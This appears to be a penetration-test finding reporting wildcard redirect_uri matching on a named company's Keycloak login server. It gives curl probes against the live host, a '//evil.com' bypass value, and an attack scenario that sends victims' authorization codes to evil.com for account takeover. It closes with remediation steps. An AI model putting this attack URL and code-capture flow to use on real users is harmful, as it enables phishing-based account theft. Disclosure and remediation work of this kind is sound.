# Finding 17: OAuth redirect_uri Wildcard Matching (Authorization Code Theft)

**Date**: 2026-12-09
**Target**: id.northwestregisteredagent.com (Keycloak OIDC server)
**Severity**: High
**CVSS Score**: 7.4 (CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:N/A:N)
**CWE**: CWE-601 (URL Redirection to Untrusted Site), CWE-346 (Origin Validation Error)

## Summary

The Keycloak OIDC server for `northwestregisteredagent.com` uses wildcard/prefix matching for `redirect_uri` validation instead of exact URI matching. Any path under the registered origin is accepted, allowing an attacker to redirect authorization codes to arbitrary sub-paths under `accounts.northwestregisteredagent.com`. Combined with an open redirect at any such path, this enables full OAuth authorization code theft.

## Technical Details

### Vulnerability

Keycloak's `ctfrontend` client appears configured with `accounts.northwestregisteredagent.com` as a valid redirect origin using pattern matching rather than exact URIs. This allows redirect_uri values with any path, including paths that are not registered.

### Proof of Concept

**Standard registered path (baseline):**
```bash
curl -s -D - -o /dev/null \
  "https://id.northwestregisteredagent.com/auth/realms/northwestregisteredagent.com/protocol/openid-connect/auth?client_id=ctfrontend&response_type=code&redirect_uri=https%3A%2F%2Faccounts.northwestregisteredagent.com%2F&scope=openid&code_challenge=AAAAAAAAAAAAAAA&code_challenge_method=S256"
# → HTTP 200 (login page shown — redirect_uri accepted)
```

**Arbitrary, unregistered path (should be rejected):**
```bash
# Path that cannot possibly be a registered redirect URI
redirect_uri=https://accounts.northwestregisteredagent.com/this/path/definitely/not/registered

curl -s -D - -o /dev/null \
  "https://id.northwestregisteredagent.com/auth/realms/northwestregisteredagent.com/protocol/openid-connect/auth?client_id=ctfrontend&response_type=code&redirect_uri=https%3A%2F%2Faccounts.northwestregisteredagent.com%2Fthis%2Fpath%2Fdefinitely%2Fnot%2Fregistered&scope=openid&code_challenge=AAAAAAAAAAAAAAA&code_challenge_method=S256"
# → HTTP 200 (login page shown — redirect_uri INCORRECTLY accepted)
```

**Double-slash bypass (additional bypass vector):**
```bash
redirect_uri=https://accounts.northwestregisteredagent.com//evil.com

curl -s -D - -o /dev/null \
  "https://id.northwestregisteredagent.com/auth/realms/northwestregisteredagent.com/protocol/openid-connect/auth?client_id=ctfrontend&response_type=code&redirect_uri=https%3A%2F%2Faccounts.northwestregisteredagent.com%2F%2Fevil.com&scope=openid&code_challenge=AAAAAAAAAAAAAAA&code_challenge_method=S256"
# → HTTP 200 (also accepted — double-slash path not normalized/rejected)
```

**Control — different domain is correctly rejected:**
```bash
redirect_uri=https://evil.com
# → HTTP 400 (correctly rejected)
```

### Attack Scenario

1. Attacker identifies any open redirect under `accounts.northwestregisteredagent.com`
   - Example: `/logout?returnTo=https://evil.com` or `/redirect?url=https://evil.com`
2. Attacker constructs malicious KC authorization URL:
   ```
   https://id.northwestregisteredagent.com/auth/realms/northwestregisteredagent.com/protocol/openid-connect/auth
     ?client_id=ctfrontend
     &response_type=code
     &redirect_uri=https://accounts.northwestregisteredagent.com/logout?returnTo=https://evil.com
     &scope=openid
     &code_challenge=ATTACKER_PKCE_CHALLENGE
     &code_challenge_method=S256
   ```
3. Victim clicks malicious link → authenticates → KC sends `?code=AUTH_CODE` to the open redirect → victim is forwarded to `evil.com?code=AUTH_CODE`
4. Attacker captures the authorization code and exchanges it (they know the PKCE verifier they used)

**Without a secondary open redirect**: Wildcard matching still enables code injection at any sub-path, e.g., a path the application serves an attacker-controlled response at (via parameter injection, path confusion, etc.)

### Double-Slash Redirect Analysis

The `//evil.com` path is accepted by KC without normalization. Some reverse proxies (nginx with `merge_slashes on`) normalize `accounts.northwestregisteredagent.com//evil.com` to `accounts.northwestregisteredagent.com/evil.com` (staying on-domain). However, if the front-end proxy normalizes it differently or if the backend interprets `//evil.com` as a protocol-relative reference, this could directly redirect to `evil.com`. This requires further testing with actual proxy configuration access.

## Impact

- **Authorization Code Theft**: If any open redirect exists under `accounts.northwestregisteredagent.com`, attacker can steal KC authorization codes
- **Account Takeover**: Exchanged authorization codes yield access tokens for victim's NWRA account
- **Scope**: Any user who clicks a crafted URL — phishing or link injection attack
- **PKCE Partial Mitigation**: PKCE is enforced, so the authorization code alone isn't exchangeable without the PKCE verifier the attacker chose — however, since the attacker constructs the full authorization request, they know the PKCE verifier for codes from their crafted URLs

## Standards Reference

- **RFC 6749 Section 3.1.2**: "The authorization server MUST require exact redirect URI matching" (for public clients)
- **OAuth 2.0 Security Best Current Practice (RFC 9700)**: "Clients and authorization servers MUST use exact matching...Wildcard patterns...are NOT RECOMMENDED"
- **NWRA specific**: KC's `ctfrontend` is a public client (browser-based) — exact matching required per RFC

## Remediation

1. Configure Keycloak client `ctfrontend` to use **exact** redirect URI matching (disable wildcard patterns)
2. Register only specific, necessary redirect URIs (e.g., `https://accounts.northwestregisteredagent.com/auth/callback`)
3. Audit all registered redirect URIs in the KC admin console and remove wildcards/patterns
4. In KC Admin > Clients > ctfrontend > Valid Redirect URIs: replace `accounts.northwestregisteredagent.com/*` with exact URIs
